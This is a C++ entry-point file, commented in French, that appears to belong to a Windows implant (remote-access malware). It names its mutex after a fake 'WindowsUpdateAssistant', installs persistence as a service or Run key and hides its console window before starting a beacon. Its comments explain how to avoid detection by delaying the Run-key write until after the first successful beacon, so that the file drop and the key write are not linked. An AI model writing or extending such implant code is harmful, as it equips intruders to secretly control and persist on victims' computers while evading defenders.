#include "beacon.h"
#include "commands.h"
#include "commands_internal.h" 
#include "persistence.h"
#include "service.h"
#include "log.h"
#include <windows.h>
#include <string>

namespace {

// Instance unique PAR SESSION : deux implants dans la meme session se
// trahissent (deux processus identiques, deux beacons pour un seul agent).
// Le prefixe "Local\" limite la portee a la session courante : le service
// (session 0) et l'agent utilisateur (session 1) peuvent donc coexister.
constexpr wchar_t InstanceMutexName[] = L"Local\\WindowsUpdateAssistant";

// Handle conserve jusqu'a la fin du processus : tant qu'il vit, le nom est
// reserve et une seconde instance echoue.
HANDLE g_instance_mutex = nullptr;

bool acquire_single_instance() {
    g_instance_mutex = CreateMutexW(nullptr, FALSE, InstanceMutexName);
    if (!g_instance_mutex) {
        return true;   // echec d'allocation : on continue plutot que de bloquer
    }

    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        CloseHandle(g_instance_mutex);
        g_instance_mutex = nullptr;
        return false;
    }
    return true;
}

}  // namespace

namespace {

// Construit une session a partir du cwd du process. Utilisee en mode
// console uniquement (le mode service a sa propre init dans service_main).
Session make_console_session() {
    Session session;
    session.cwd = cmd::current_directory();
    return session;
}

}  // namespace

int main(int argc, char** argv) {
    // Mode installation explicite via la ligne de commande
    if (argc > 1 && std::string(argv[1]) == "--install") {
        return install_persistence() ? 0 : 1;
    }

    // Une seule instance par session : sortie silencieuse sinon.
    if (!acquire_single_instance()) {
        return 0;
    }

    // 1. Tenter de se connecter au SCM (si lance par le Service Control Manager)
    int res = run_as_service();
    if (res == ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
        // 2. Si on n'est pas lance par le SCM :
#ifdef NDEBUG
        // En Release : le chemin eleve installe le service et lui cede la main.
        // En revanche, le chemin utilisateur est DIFFERE : la cle Run n'est
        // ecrite qu'apres le premier beacon reussi (voir start_implant), pour
        // ne pas correler le depot du fichier et l'ecriture de la cle.
        if (process_is_elevated() && install_persistence()) {
            return 0;
        }

        ShowWindow(GetConsoleWindow(), SW_HIDE);
        Session session = make_console_session();
        start_implant(session);
        return 0;
#else
        // En Debug : persistance immediate, logs en direct.
        install_persistence();
        Session session = make_console_session();
        start_implant(session);
        return 0;
#endif
    }
    return res;
}
